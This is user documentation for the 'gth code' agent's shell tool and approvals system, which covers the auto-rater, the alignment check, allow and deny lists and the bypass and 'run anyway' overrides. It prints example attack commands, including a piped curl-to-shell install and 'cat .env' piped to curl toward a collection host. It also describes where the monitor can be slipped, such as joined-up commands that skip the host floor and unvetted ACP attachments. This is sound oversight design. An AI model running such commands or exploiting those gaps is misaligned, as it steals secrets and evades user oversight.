# Shell tool & approvals

In `gth code`, the agent can run shell commands so it can test its own work — run your suite, check
`git status`, install a package — instead of only reading and writing files. **Approvals** decide
which of those commands run on their own and which stop to ask you — and, at the strictest modes,
which file edits and tool calls do too. There is one setting, and it is a ladder of five modes.

## The main use case: let the agent run your tests, on your terms

Goal: while you work in `gth code`, the agent runs your test suite as it goes, and you decide which
of its other commands are allowed to run.

The general-purpose shell tool (`run_shell_command`) is **on by default in `code` mode**, so you
already have it — just start a session:

```bash
gth code "add a retry to fetchOrders and make the tests pass"
```

Every session starts at **`assisted`**, the default mode: the auto-rater rates each command before
it runs. A command it rates safe (running your tests, `git status`) executes with no prompt.
Anything else stops and asks you, on the full-screen interface `gth code` starts in by default:

```
The agent wants to run a shell command via run_shell_command
  1 │ rm -rf node_modules
⚠ Auto-rater (destructive): this can destroy work or data, but undoing it is possible from inside this session.
    the rater's own words:
  1 │ deletes a directory tree without confirmation
[s]/[a] will remember:
  1 │ rm -rf node_modules
    stored as:
  1 │ { "type": "shell", "matcher": "exact", "pattern": "rm -rf node_modules" }
[d] will refuse this exact call, and save it to this project:
  1 │ rm -rf node_modules
    recorded as:
  1 │ { "type": "shell", "matcher": "exact", "pattern": "rm -rf node_modules" }
Approve?  [o]nce   [s]ession   [a]lways   [N]o   [d]eny always
```

The plain surface (`--no-tui`) asks the same question and takes the same answers; it spaces the menu
differently, as `Approve? [o]nce / [s]ession / [a]lways / [N]o / [d]eny always:`.

The command and the rater's explanation are written by a model, so they are shown inside a numbered
frame: a line of either one can never sit flush-left where the prompt's own lines are, and a
command that spans twenty lines is shown whole rather than cut down to its first.

- **once** — run this one command, then keep asking.
- **session** — run it and stop asking about **that exact command** for the rest of this session.
  It is remembered as the entry shown on the prompt, so a longer command that merely starts with it
  (`rm -rf node_modules dist`) asks again. To trust a whole family of commands at once, write a
  pattern in `approvals.allow` yourself (below) — breadth is always something you choose in a file
  you can read, never something inferred from one answer to one prompt.
- **always** — same as session, but also remembered across future sessions (persisted to
  `.gsloth/.gsloth-settings/shell-allowlist.json`).
- **No** (the default — just press Enter, or any key that is not one of these) — reject it. The
  agent is told what it can do next: run the same command with a justification, run a different one,
  or ask you — so it changes course instead of retrying the same thing or giving up.
- **deny always** — reject it *and stop being asked*: the entry shown under `[d]` is saved to
  `.gsloth/.gsloth-settings/shell-denylist.json` in your project, so the same call is refused
  outright the next time the agent tries it and in every later session. It is the mirror of
  **always**, in the same folder and the same entry grammar, and you can read and edit it — or lift
  one refusal from inside a session with `/approvals undeny <number>`, which is what `/approvals`
  numbers each refusal for. **In an editor over ACP this answer is *Reject and remember*, and
  `/approvals` is offered there too** — the agent advertises it to the client, so it appears in the
  editor's own command list and lists and lifts the same refusals.
  Shown whenever an entry can be formed, which is more often than
  **session**/**always** are offered: a command the gate cannot read (`ls && rm -rf build`) can be
  refused permanently even though it can never be approved permanently, and so can a
  **catastrophic** one.

  **A refusal outranks an approval.** If the same call matches both a saved approval and a saved
  refusal, it is **refused** — the two files are the one place your saved answers can contradict each
  other, and the more restrictive one always wins. The refusal is also consulted at every approval
  mode, `bypass` included: `bypass` means *stop asking me to approve things*, not *ignore what I have
  already refused*. So the way to undo a refusal is to remove it, with `/approvals undeny <number>`
  or by editing the file — never by approving the same command again or by switching mode.

  **It refuses that exact command, not a family of them.** `git reset --hard` saved this way does
  not cover `git reset --hard HEAD`, which is asked about again — the entry stores the command you
  were shown, and nothing widens it on your behalf. For a whole family, write a `glob` or `regexp`
  entry in `approvals.deny` (below), or broaden the saved entry in the file by hand.

**If you break one of those files by hand, the session that reads it says so.** A file that cannot be
read at all is reported as an error naming the file, and nothing saved in it is in force until you fix
it. A single entry that cannot be read is reported the same way, naming its position in the file; the
entries around it still hold. The denylist is read at every approval mode, so a break there is
reported straight away; the allowlist is not consulted at `bypass` at all, so a break in that one goes
unmentioned until a session that does read it.

**What is lost is not simply asked about again.** An entry that is not in force does not exist as far
as the gate is concerned, so a call it covered is left to the rest of the gate: it may be refused by
another rule, it may run without asking — at `bypass`, or where a saved approval matches the same
command — or you may be prompted. A broken denylist is the case to watch, because there the calls you
refused are the ones now decided by something else.

**Nothing you save will overwrite a file that could not be read.** While a file is broken it is left
exactly as you left it, so whatever it holds is still on disk: fix the error the session reported and
all of it is back in force in your next session. An answer you give in the meantime holds for that
session only and is not written to the file — you are told each time that it was not saved.

**Repairing the file does not take effect in the session that reported it.** Each file is read once
per session and the result is kept, so a session that failed to read one goes on refusing to write it
however you edit it in the meantime. Fix the file, then start a new session and answer again to
record it for good.

**A file with nothing in it to recover counts as one that could not be read**, so it is not written
to either — but the notice says there is nothing to get back rather than promising your entries. That
covers a file emptied to nothing, one an editor left holding only a blank line, and one cut short to a
stray brace. Delete it, or put an empty pair of braces in it, and saving works again in your next
session.

A file with one unreadable *entry* is a different case: that file was read, so the entries around the
bad one are in force and the next answer you save is written normally, which does not carry the
unreadable entry over. Fix that entry before saving if you want to keep it.

**A file that can be read but cannot be WRITTEN is a different case again** — a checkout mounted
read-only, a settings directory that is not there, a full disk. Nothing in the file is at risk and
nothing needs fixing in it; the answer simply has nowhere to go. It applies for the rest of that
session and no further, `/approvals` lists it as a session answer rather than a saved one, and you are
told for each answer that was not written down. The same goes the other way: if `/approvals undeny`
cannot rewrite the file, the refusal is lifted for that session and is still in the file, so it
refuses again in the next one — and the notice says so instead of promising it is gone.

**Anything else you keep in one of these files is kept.** They are files people edit, and a top-level
key that is not `version` or `grants` — a note to yourself, a block your own tooling reads — is
written back untouched every time gaunt-sloth rewrites the file. It is carried, not interpreted:
nothing outside `grants` ever decides anything about a call.

### Where the prompt is written

This depends on which surface you are in, and it matters only when you are capturing a session to a
file.

**On the plain surface (`--no-tui`)** every line of the prompt goes to **stderr**, including the
`Approve?` menu — a prompt is not program output, and one written across both streams cannot
promise the order its lines arrive in once they are going to different places.

Two consequences to know about:

- Piping stdout captures the session but **not** the prompt, so `gth code --no-tui | tee session.log`
  leaves the log without the command you were asked about or the rating on it. To keep both in one
  file, redirect stderr as well:

  ```bash
  gth code --no-tui 2>&1 | tee session.log
  ```

- Discarding stderr (`2>/dev/null`) hides the prompt while the session still waits for your answer,
  so the run looks hung when it is simply asking you something you cannot see. Redirect it to a file
  rather than throwing it away.

**On the default full-screen interface** the whole session, prompt included, is painted to stdout,
so `2>` collects nothing of it. That interface repaints rather than scrolling, and is not what you
want to capture to a file — use `--no-tui` when you need a log.

### What the rater can say

The word in brackets after `Auto-rater` is one of four outcomes:

The prompt says which one it is, in words as well as colour, because a terminal without colour is a
terminal you still have to decide in.

- **safe** — runs with no prompt.
- **destructive** — harmful, but you could undo it from inside the session: `rm -rf node_modules`,
  `git reset --hard`. Asks you, with every choice above; at Auto a second check asks first whether
  the command is what *you* asked for
  ([below](#at-auto-a-second-check-asks-whether-you-asked-for-it)), and where that does not settle
  it the agent gets a few rounds to narrow or justify it — you are asked when those run out, and you
  are shown that whole argument, round by round, when you are. The exception is a command one of the
  checks below decides on its own — naming a host, or expanding an environment variable into a
  script: those get no rounds of argument at all, because no answer the agent could give would
  change them. A host-naming one still goes to the second check, since whether *you* asked for that
  fetch is not something the agent's argument could have supplied.
- **catastrophic** — cannot be undone from inside the session: `mkfs`, `DROP DATABASE`,
  `terraform destroy -auto-approve`, `kubectl delete namespace production`. Shown in red, saying
  that undoing it would need something outside the session. It asks you *every* time: **session**
  and **always** are not offered at all for this outcome, so approving one `terraform destroy`
  never approves the next one. **deny always** is still offered — refusing more is never the thing
  that needs withdrawing — so the menu reduces to `[o]nce`, `[N]o` and `[d]eny always`.
- **attack** — the command's own structure shows something hostile: it goes after a credential for
  its own sake, escalates privilege, installs persistence, impersonates a hostname, or hides what it
  really runs. This one **ends the run** instead of asking. In an interactive session you first get
  a red banner (below); where there is nobody to ask — CI, a one-shot `gth exec` — the run simply
  ends. (The API servers have no shell tool.) If the command is legitimate and you need it regularly, put it in `approvals.allow`
  (below) — that list is checked before the rater. That holds only inside the project: for a
  command whose working directory is outside it, the allow list is not consulted, so the command
  is rated and halts whatever it lists.

#### The red banner: getting past an `attack` verdict

Interactively, an `attack` verdict stops on a red banner rather than ending the session outright.
It shows the command and the rater's reason — both framed, like every other untrusted string here —
says that the consequences may be irreversible, and offers exactly one way through: **type
`run anyway` and press Enter**.

It is not the approval dialog and it does not behave like one. There is no key, no menu and no
scope. Anything else stops the run — any other text, Enter on its own, a near miss like `run` or
`run anyway please` — and it stops on the first answer rather than asking again. In the TUI you can
stop with text already typed too, and the two ways out cost different things: `q` or `Esc` return
you to the session, while `Ctrl+C` stops by exiting `gth`.

`run anyway` runs **that one command and nothing else**. Your approvals mode does not change,
nothing is written to the allow-list, and the next identical command is rated — and halted — all
over again. If you find yourself typing it repeatedly, that is the signal to declare the command in
`approvals.allow` instead.

Anything the rater cannot assess lands on **destructive** and says so; it never falls back to safe.
Pushing and publishing to somewhere your project already configures — `git push`, `npm publish`,
`docker push` — is ordinary work: the rater may well ask about it, but it never ends the run.

**Read the sentence, not just the word in brackets.** Because "could not assess" also lands on
**destructive**, the bracketed word alone cannot tell you whether a model looked at the command and
judged it, or whether the gate never got an answer. The reason says which, and says what went wrong:
"the auto-rater did not answer within 30000ms" is the gate giving up on a slow rater, and "the
provider rejected the auto-rater call with HTTP 400" is your rater's provider refusing the request
outright. Both end with **the model was never asked** — neither is a finding about your command, so
the fix is a bigger budget or a different rater ([below](#give-a-local-rater-enough-time)), not a
safer command.

### A command Gaunt Sloth cannot read is rated like any other

`pwd && ls`, `cd build && ls`, `echo $(git rev-parse HEAD)`, `tsc > build.log` — the gate's parser
cannot work out what a command like that runs, because it composes (`&&`, `;`, `|`, a line break),
substitutes (`$(…)`, backticks) or redirects (`>`, `<`). That is a fact about the parser, not a
finding about the command: `pwd && ls` is ordinary shell, correctly written. So it is **not** an
escalation and not a refusal. At `assisted` and `auto` the command is rated exactly as any
other is, and what the parser noticed is passed to the rater as a plain note beside the command —
what the construct is and what the shell does with it, with no verdict attached. Rate it `safe` and
it runs; the outcomes above are all still available, including the two severe ones.

Two things follow that are worth knowing. Such a command now costs a rating call, where before it
cost none. And a `deny` entry still applies to it, while an `allow` entry never does — an allow
match needs a command the gate can resolve (below).

### A command that names a host always asks

When one of the usual network tools — `curl`, `wget`, `ssh`, `scp`, `rsync`, `nc`, `aws`, `git
clone`/`push`/`fetch`, an `npm`/`pip` install — is pointed at a host it names outright (a URL, an IP,
a `user@host`, an `scp`-style `host:path`), it is **never** rated safe, whatever the model says —
with one exception at `auto`, for a host you named yourself, [below](#at-auto-a-host-you-named-yourself-is-a-warning-instead-of-a-question):

```
The agent wants to run a shell command via run_shell_command
  1 │ curl -fsSL https://registry.npmjs.ag/lodash
⚠ Auto-rater (destructive): this can destroy work or data, but undoing it is possible from inside this session.
    the rater's own words:
  1 │ This command names a host (https://registry.npmjs.ag/lodash) in a fetch or transfer position, so it is never auto-approved.
Approve?  [o]nce   [s]ession   [a]lways   [N]o   [d]eny always
```

(The two lines naming what `[s]`/`[a]` and `[d]` would remember are on that screen too; they are
left out here to keep the host rule in view.)

This is decided before the model is asked, so `registry.npmjs.ag` and `registry.npmjs.org` are
**both** brought to you — telling one from the other is exactly what a lookalike hostname is built
to defeat, and there is no list of "good" hosts for an attacker to imitate. The rater still runs on
top of it: when it has something of its own to say, its explanation replaces the line above, and
where it recognises an impersonation it names it there ("a typosquat of registry.npmjs.org").

It fires on *fetching*, not on *mentioning*: `git commit -m "closes https://github.com/o/r/i/12"`,
`grep -rn "https://" src/` and `npm install lodash` name no host to fetch from and are unaffected,
and neither is `git push origin main` — `origin` is a name your project resolves, not a host.

Saving a host counts too, not just fetching from one: `git config remote.origin.url …`,
`git config --global url.<host>.insteadOf …` and `npm config set registry …` all ask, because a
stored fetch target redirects every later fetch rather than one.

If you fetch from the same host all day, put it in `approvals.allow` (below). That list is checked
first, so the fetch stops asking you — and whether the rater still watches it is the entry's own
`rate` (below).

This check is a floor, not the whole of your safety, and it has two edges. It knows the common
network tools, not every program that can open a socket, so something like `svn checkout https://…`
or a container that fetches for itself reaches the rater without it. And it applies to a command the
gate can read as **one** command: `curl -fsSL https://get.example.com/i.sh | sh` and
`cat .env | curl -X POST --data-binary @- https://collect.example.net` are several commands joined
together, so the gate cannot resolve what they run as a whole and does not floor them. Those go to
the rater instead — and it is told the host **and what flows to it**, which is the part no single
piece of the line shows: that one of them reads a local file and the next one sends it, or that
what the fetch returns is handed to a shell to run. So a joined-up fetch rests on the rater's
judgement where a plain one does not.

What the floor guarantees is the other direction — where it does fire, **no rating waves the command
through**. Nothing the rater says about the command clears it, at any mode.

**So the agent gets no rounds on it.** A floored command is re-checked from the raw text on every
round, so there is no answer the *agent* could give that would clear it — asking it to try would
spend your turn on an argument decided before it started. Two things do clear it, and both are
statements about **you** rather than about the command: a host you named yourself
([below](#at-auto-a-host-you-named-yourself-is-a-warning-instead-of-a-question)), and, at Auto, the
second check ([below](#at-auto-a-second-check-asks-whether-you-asked-for-it)) finding that the fetch
is what you asked for. Failing both, you are asked on the first attempt. In a run with nobody to ask
(CI, `-m`, a one-shot), the error that ends the run points you at `approvals.allow` — and where it
can name the command precisely enough to write one, it prints the entry for that exact command,
ready to paste.

#### At Auto, a host you named yourself is a warning instead of a question

There is one exception, and only at `auto`: where **you** wrote the host — every host the command
names, verbatim, in one of your own messages this conversation — the rule above does not fire, and
you are **told** the fetch happened rather than **asked** whether it may:

```
⚠ Ran a command that reaches https://example.com/install.sh without asking you, because your own
  message named that host and approvals is set to auto. The auto-rater found nothing wrong with it.
  Check the host is the one you meant.
```

Asking you to confirm a URL you had just typed was the whole of what `auto` was interrupting you
for. The comparison is exact and word-for-word: a URL you pasted authorises *that* URL and nothing
that merely starts with it, a host the agent went and **found for itself** — by opening a file with
a tool, or fetching a page — authorises nothing, and a command naming two hosts where you named one
still asks.

The file **you** fed the command is a different thing from a file the agent opened, and it does
count as your input: an `exec` prompt file, `ask -f`, piped stdin — each command takes its own rung
under [`commands`](#the-extras-rater-allow-deny-escalate). What `review` and `pr` are
handed does not: the diff, and the pull request's own description, are fetched by Gaunt Sloth and
handed to the agent to *examine*, so they never authorise a fetch however those verbs are
configured.

**One gap in the other direction, worth knowing if you drive Gaunt Sloth from an editor.** Over ACP,
a file or link you attach is composed into the same message as your own words, so an address it
carries reads as one you named — even though the editor put it there and you may never have opened
it. At `auto`, attaching a link you have not checked can therefore authorise a fetch to it. Until
that is closed, treat an attachment as something you have vouched for.

Everything else is unchanged — **the rater
still rates the command**, so a lookalike hostname it recognises is still named to you, anything it
rates worse than safe still does not run on the strength of the carve-out alone, and the `deny` and
`escalate` lists still decide first. (What can clear a `destructive` rating is the
[second check](#at-auto-a-second-check-asks-whether-you-asked-for-it) below, which asks a different
question and tells you when it does.) If you want a particular host confirmed every time even so,
put it in `approvals.escalate`.

What you are trading is one case: a deception good enough that the rater sees nothing wrong with it.
Where that happens you now find out from the warning above instead of from a prompt — which is why
the warning names the host and asks you to look at it.

The rater is only as good as the model behind it. On a small or local model, prefer the `write` mode
(below) or point the rater at a stronger model with `approvals.rater`.

### At Auto, a second check asks whether you asked for it

Everything above is one model answering one question: *is this command dangerous?* It is asked about
the command and nothing else — not your messages, not what the agent said the command was for, not
the argument so far. That is on purpose. The whole of its input is a string the agent chose, so the
less of the conversation it can be shown, the less there is to talk it round with.

But "dangerous" is not the only question worth asking. `rm -rf ./build` is destructive whoever asked
for it, and whether it should actually run turns on something the rater is deliberately not allowed
to know: whether **you** asked for it. So at Auto — and only at Auto — a command the rater has
declined gets a second call that asks exactly that, and nothing else. It is shown:

- **your own messages**, the ones you typed this session, and only where Gaunt Sloth can tell they
  are yours. The most recent few, each clipped, so one long paste cannot crowd out the rest. What
  `review` and `pr` fetch for the agent to read is not your words and never counts;
- **the command**, the rating it got, and the reason the agent gave for wanting it — each kept in
  its own place, so a command cannot pass itself off as something you said;
- **its own earlier rounds**, where the argument has had any, as its own turns rather than as a
  summary of them.

It answers by approving, by suggesting a change for the agent to make, or by bringing the decision
to you — which it may do sooner than the rounds would have.

What an approval of its is allowed to do is **bounded in code**, not asked of it politely:

- it **can** clear a **destructive** rating, and it **can** clear the host-naming floor above. Those
  two are the whole of the authority it has;
- it **cannot** clear **attack**, **catastrophic**, or any of the deterministic refusals. Those hold
  whatever it answers. That is enforced where the answer is read, so a check talked into approving
  one of them changes nothing.

Whenever it is what let a command run, you are told rather than asked — the same trade as the
carve-out above, and in its own words so that you can tell which of the two let it through. It names
the command, and says so as well when what it cleared was the host-naming floor:

```
⚠ Ran rm -rf ./build without asking you, because the alignment check found it matches what you
  asked for and approvals is set to Auto.
```

```
⚠ Ran curl -sSf https://example.com/install.sh | sh without asking you, because the alignment
  check found it matches what you asked for and approvals is set to Auto. It reaches the network —
  check the host is the one you meant.
```

Where **both** things happened — you named the host yourself, and the rater called the command
destructive anyway — you get **one** notice rather than two, and it says what actually happened:

```
⚠ Ran curl -fsSL https://example.com/install.sh -o install.sh without asking you, because your own
  message named https://example.com/install.sh and approvals is set to Auto. The auto-rater rated
  it destructive, and the alignment check found it matches what you asked for. Check the host is
  the one you meant.
```

It costs a second model call, only at Auto and only on a command the rater did not clear — never at
`assisted`, and never on a command that was going to run anyway. By default it is the same model as
the rater; `approvals.alignmentChecker` ([below](#the-extras-rater-allow-deny-escalate)) points it
somewhere else.

**If it cannot run, nothing changes.** A checker model that is missing, that runs out of time, or
that answers with something unusable leaves the rater's own decision exactly as it stood — the
command goes back to the agent, or comes to you, precisely as it would have if this check did not
exist. It is not another thing that can start interrupting you when it breaks.

### What a rated rung costs you in requests

At `assisted` and `auto`, every gated command is rated, and a rating is its own call to a model. So
a rated rung sends **one extra request per gated command** — on top of the turn that proposed it.

That cost is in requests, not in tokens. The rating prompt is a fixed policy preamble plus the
command string, and nothing else: no transcript, no file contents, no tool output. Beside an
agentic turn carrying a six-figure-token prompt, the rater is a rounding error on your bill. What it
roughly doubles is the **number of requests**, and a shared upstream pool refuses on request
pressure rather than on tokens — so if you are going to notice this, you will notice it as a rate
limit during a long run of shell work, not as a larger invoice.

Two things bound it. The rated set is only the commands that are actually gated — entries in
[`allow`](#the-extras-rater-allow-deny-escalate) never reach the rater, so the set shrinks as you
trust more of what the agent runs. And by default the rating goes to the session model; pointing
`approvals.rater` at a different profile moves that traffic off the model doing the work, which
matters when the two share one quota.

### Give a local rater enough time

One rating call gets **30 seconds** by default, and that is a hosted-model number. A local model is
slower, and — awkwardly — the harder the command, the longer it thinks, so a fixed budget cuts off
exactly the commands that most needed rating. Measured on a 12B over Ollama, the same set of
commands took anywhere from 6 seconds to nearly two minutes.

When the rater runs out of time the command is escalated rather than approved, which is safe but is
also the opposite of what `assisted` and `auto` are for: you end up being asked about
everything, and nothing tells you why. So gth says so, once per occurrence, and you can raise the
budget:

```json
{
  "approvals": {
    "mode": "auto",
    "rater": "local-rater",
    "raterTimeoutMs": 120000
  }
}
```

It is a number you set rather than one gth guesses from the provider, because a guess about your
hardware that turns out wrong fails quietly.

The same number covers the [second check](#at-auto-a-second-check-asks-whether-you-asked-for-it) at
Auto — the whole check, not each turn of it. There is deliberately no separate setting: this is the
one budget you own for one gate decision, and a second number to keep in step with it is mostly a
way to get one of the two wrong.

To have the agent run tests *without* a rating call, give it the fixed `run_tests` dev-command tool:
you set the exact command, so there is nothing for the model to compose and **nothing for the rater
to judge**. What it does not escape is the mode: whether a call runs on its own or comes to you is
the mode's row in [the table below](#the-ladder-approvals), for this tool as for every other. Put
this in `.gsloth.config.json` at your project root:

```json
{
  "commands": {
    "code": {
      "filesystem": "all",
      "builtInTools": {
        "gth_checklist": true,
        "gth_grep": true,
        "run_tests": { "command": "npm test" },
        "run_shell_command": { "detachAfter": 300000 }
      }
    }
  }
}
```

Now `run_tests` runs `npm test` on demand, while any *other* command the agent composes (a `git`
commit, `npm install`, a one-off script) is an ordinary shell command and gets whatever the mode in
force does with one — the auto-rater at `assisted` and `auto`. The `detachAfter` bump lets one
command hold the session for up to 300000 ms (5 minutes); the default is 120000 ms.

### Long commands run in the background

A command still running at `detachAfter` is not killed. It moves to the background: the call
returns the output so far and a handle such as `bg-1`, and the agent gets its turn back while the
command keeps running. When it ends, gaunt-sloth sends the agent a labelled harness notice with the
command's output, so the agent never has to wait or poll. In the TUI, if the agent had already
stopped, the notice starts a new turn and you see it arrive. The agent can check on a running
command with `read_background_output` and end it with `stop_background_command`. You can do the
same with `/background` in an interactive session: list the commands, show one's output, or stop
one (see [Slash commands](interactive-sessions.md#slash-commands)).

The agent decides how long a command lives. Each of these tools takes `background: true`, which
starts a command in the background at once (a dev server, a watcher), and `timeoutMs`, which kills
it that many milliseconds after it started. There is no ceiling on `timeoutMs`. A kill always says
that gaunt-sloth killed the command and why, so the agent does not mistake it for a failure.

Your approval covers the whole run of a command, however long it lasts. `background` is part of the
call, and the call is gated the same way with or without it.

Ending the session, or `/clear`, kills every background command with its process tree. In a
`gth exec` run, the run stays open until every background command has ended. A command started
there without `timeoutMs` is killed at `unattendedTimeout` (default 600000 ms, ten minutes), so a
forgotten dev server cannot hold the run forever. ACP, AG-UI, `review` and `pr` cannot deliver a
notice, so nothing runs in the background there: `background: true` and a `timeoutMs` above
`detachAfter` are refused, and a command still running at `detachAfter` is killed. See [Tools configuration](../configuration/tools.md#general-purpose-shell-tool-run_shell_command)
for the full table.

Similarly, the agent can pass an optional `cwd` argument to `run_shell_command` to execute a command
in a specific subdirectory without writing compound prefixes like `cd packages/app && pnpm test`.
Because `cd sub && cmd` forms a compound command, approval allow rules and grants keyed on `cmd` fail
to match it and stop to prompt; passing `cwd` keeps the command simple (`pnpm test`), allowing
in-project grants to apply across any subdirectory. When `cwd` points outside the project,
confirmation is always required across `manual`, `write`, `assisted`, and `auto` modes even if a
matching grant exists. Allow entries and grants do not apply outside the project at all, so in a
run with nobody to ask such a command stops the run even when it is rated `safe`; the stop names
the working directory and the project directory. To run such a command, run it in a session where
a person can confirm it, or use `bypass` as a last resort. If the rater calls it an `attack`, only
an interactive session's red banner (above) or `bypass` gets past the halt.

A per-command `builtInTools` object **replaces** the default set entirely, which is why
`gth_checklist` and `gth_grep` (the two defaults) are listed explicitly — drop them and they are
gone.

### When the rater cannot answer at all

A bigger budget does not help every rater, because some models cannot answer the rating question in
the first place. A model that runs in thinking mode at its provider may have the request refused
outright — the rater asks for a structured verdict, and the provider rejects the shape it has to
send. Then every call fails, every command escalates, and every explanation is the same sentence.
That reads exactly like a gate that has become unbearably noisy, and the one conclusion it does not
suggest is the true one.

So after **three rating calls in a row have failed**, with none answered in between, gth says so
once for the session — naming the rater model and the provider's error — and then stays quiet. One
answered rating clears the count, because a rater that fails on one command and answers on the next
is a different problem from a rater that cannot answer at all.

The fix is a different rater, not a safer command: point `approvals.rater` at a profile whose model
can return a structured verdict. Nothing else changes while it is broken — a rating that fails still
lands on **destructive** and still asks you, so no command is approved on the strength of a rater
that never spoke.

## The ladder: `approvals`

There is one approvals setting, and it takes the mode name:

```json
{ "approvals": "assisted" }
```

| Mode | What it is for | Rater |
|---|---|---|
| `manual` | For a handful of commands you want to read yourself — not a mode to leave running. In this session Gaunt Sloth reads and lists files in your working folder on its own; everything else — shell, file changes, MCP and custom tools — comes to you, until you tell it to always allow a command. | no |
| `write` | Manual, for work that is mostly editing, and like Manual a bounded stretch: the built-in file tools run free inside your working folder. The shell is not confined that way, so shell commands, MCP calls and custom tools still come to you, until you tell it to always allow a command. | no |
| `assisted` | For everyday, recoverable work: safe commands run, anything riskier comes to you — usually with a line explaining what it does. Gaunt Sloth can still rewrite and delete files in your working folder without asking — "safe" means each action is checked for reaching outside that folder or harming your system, not that nothing changes. | yes |
| `auto` | For recoverable work you want to keep moving: Auto sends a risky command back to the agent to fix or justify a few times, then asks you. It is not safe — Gaunt Sloth will change and delete things, your deny list still applies, and when it does ask, you are shown the whole argument that led there. | yes |
| `bypass` | No gate, for a throwaway environment you would not mind losing. Whatever Gaunt Sloth decides to run, runs — nothing is rated and nothing is asked (a [remote agent's request](../configuration/mcp.md#approvals-the-remote-agent-asks-for) is approved with a line naming it); only your refusals still apply, both the ones in your config’s deny list and the ones you saved to this project. | no |

<!-- Every row above is a byte-for-byte copy of `APPROVAL_RUNG_DESCRIPTIONS` in
     `packages/core/src/config/shell-policy.ts`. A change to that constant and to the row it
     belongs to has to land in the same commit, or the guide and the picker describe a mode
     differently. -->

These are the same sentences `/approvals` shows in a session, so the guide and the picker cannot
describe a mode differently.

The choice you are really making is **`manual` → `assisted` → `auto`, plus `bypass`** — those four
are what `/approvals` offers you. `write` is not a further step along that line: it is `manual` with
edits inside your working folder granted as well as reads, so it is a variant of `manual` rather
than something between `manual` and `assisted`. Set it whenever you want it, with
`/approvals write` or in config; it simply does not take up a row in
[the picker](interactive-sessions.md#slash-commands).

`manual`, `write` and `bypass` consult no model at all, so they are reproducible and cost
nothing. `assisted` and `auto` each spend one rating call per gated command, and at `auto` a command
the rating did not clear spends a second one on
[the check that asks whether you asked for it](#at-auto-a-second-check-asks-whether-you-asked-for-it).

Choosing `bypass` is not choosing more trust in the rater: it switches the gate off. Nothing is
rated, nothing is asked, and the only check left is the `shell` entries in your deny list and the
refusals you saved with **deny always** — a `tool` entry is
[not compared there](#which-entries-a-mode-consults) — so what runs under it is not what some check
cleared, it is whatever the agent decided to do.

What any of these modes does and does **not** protect you from, and what has to sit outside Gaunt
Sloth to cover the rest, is
[What approvals protect you from](what-approvals-protect-you-from.md).

Switch mode for the current session with `/approvals manual|write|assisted|auto|bypass`
(see [Interactive sessions](interactive-sessions.md#slash-commands)).

### Answering a prompt that is not a shell command

At `manual` and `write`, most of what stops to ask you is not a shell command — it is an MCP call, a
tool you wired in yourself, or, at `manual`, a file write. The prompt's opening line names the call:
a gated write reads *The agent wants to use the `write_file` tool*, with the arguments framed
beneath it the same way a command is.

**An MCP call also names the server it reaches**, which is usually what you need in order to answer
at all — `create_issue` against a scratch tracker and `create_issue` against the one your team runs
on are the same tool name and a different decision:

```
The agent wants to call create_issue on the MCP server jira, via mcp__jira_create_issue
  1 │ {"summary":"ship it"}
```

`jira` is your own key under `mcpServers`, so it is the name you gave that server yourself, and
`mcp__jira_create_issue` is the registered tool name the agent called. The answers are the same
ones listed [at the top of this page](#the-main-use-case-let-the-agent-run-your-tests-on-your-terms)
— and **session** / **always** remember *that tool on that server*, so approving `create_issue` on
`jira` says nothing about the same tool name on any other server.

## The agent knows which of its tools cost you a prompt

The cheapest approval is the one that never happens, so the agent is told the posture up front: at
every mode except `bypass`, the description of each tool that needs approval gains a sentence
saying so, and the tools that run freely say nothing. Which descriptions those are follows the
mode's row in the table above — at `assisted` and `auto` only the shell is gated, so only the
shell's changes; at `manual` and `write` everything the mode does not run freely carries one.
There are three wordings, not one per mode: at `manual` and `write` the sentence says the call
*will* require your approval; at `assisted`, that it *may*; at `auto`, that the auto-rater *may
refuse* it. The last one is a different claim rather than a softer one — at Auto an unsafe-looking
command comes back to the agent first, and the agent is the one who has to do something about it.
Each sentence also tells the agent to use that tool only when the result cannot be achieved with
the other tools it has.

The auto-rater's explanation travels with its decision at `assisted` and `auto`. At Assisted it
reaches you, on the rater line of the approval prompt; at Auto a **destructive** one goes to the
agent as the reason its command was refused, and reaches you when the exchange has run out of
rounds — a **catastrophic** one comes straight to you:

```
⚠ Auto-rater (destructive): rewrites a file in place, and the path is outside the project
```

The rater judges the command in front of it and nothing else. It does not choose a different tool
for the agent to call instead — what to do about a refusal is the agent's move, and the refusal
tells it which moves it has.

## The extras: rater, allow, deny, escalate

When you need more than the mode, write the object form instead. The scalar above is exactly sugar
for `{ "mode": <value> }`:

```json
{
  "approvals": {
    "mode": "assisted",
    "rater": "safety-rater",
    "allow": [
      { "type": "shell", "matcher": "exact", "pattern": "npm test" },
      { "type": "shell", "matcher": "glob", "pattern": "git status*" }
    ],
    "deny": [
      { "type": "shell", "matcher": "exact", "pattern": "git push --force" },
      { "type": "shell", "matcher": "glob", "pattern": "npm publish*" }
    ],
    "escalate": [
      { "type": "shell", "matcher": "exact", "pattern": "terraform apply" }
    ]
  },
  "commands": {
    "pr": { "approvals": "manual" }
  }
}
```

- **`rater`** — the name of an identity profile whose model does the rating, instead of the session
  model. This is the fix for a weak main model: point it at a stronger one. A name that does not
  resolve is a config error, never a silent fallback. It is only consulted at `assisted` and
  `auto`.
- **`alignmentChecker`** — the same thing for the
  [second check at Auto](#at-auto-a-second-check-asks-whether-you-asked-for-it). It defaults to
  whatever `rater` is set to, so setting `rater` alone moves both, and you only write this one when
  you want the two questions asked by different models. A name that does not resolve is a config
  error here too. It is only consulted at `auto`, and it takes no timeout of its own — see
  [Give a local rater enough time](#give-a-local-rater-enough-time).
- **`allow`** — what you trust. Checked **before** the rater at every mode except `bypass`, so an
  allow-listed call does not stop to ask you — the one exception is the `rate` tripwire below. This
  is the supported way to make a non-interactive pipeline pass.
- **`deny`** — what never runs. A `shell` entry is checked **before** `allow` and before the rater,
  and it is the one check `bypass` keeps: choosing `bypass` means *"stop asking me"*, not *"forget
  what I told you never to do"*. An entry naming a **tool** reaches less far — see
  [Which entries a mode consults](#which-entries-a-mode-consults).
- **`escalate`** — what always asks you, whatever the mode would have done, and with no rating call.
  It outranks `allow`, including a grant you made at a prompt, so *this specific thing asks even
  though its class would not*. It is **inert at `bypass`**: that mode means *stop asking me*, and
  the mode you chose for the session wins. A stop that must survive `bypass` is a `deny` entry
  naming the command — and, like `deny`, an `escalate` entry naming a tool only reaches as far as
  the mode gates that tool.

Where entries from more than one list match the same call, **the most restrictive one wins — deny
over escalate over allow** — so the order you write them in never matters.

All three are read-only input: Gaunt Sloth merges them with what you approve or reject at the
prompt, and never writes back to your config file.

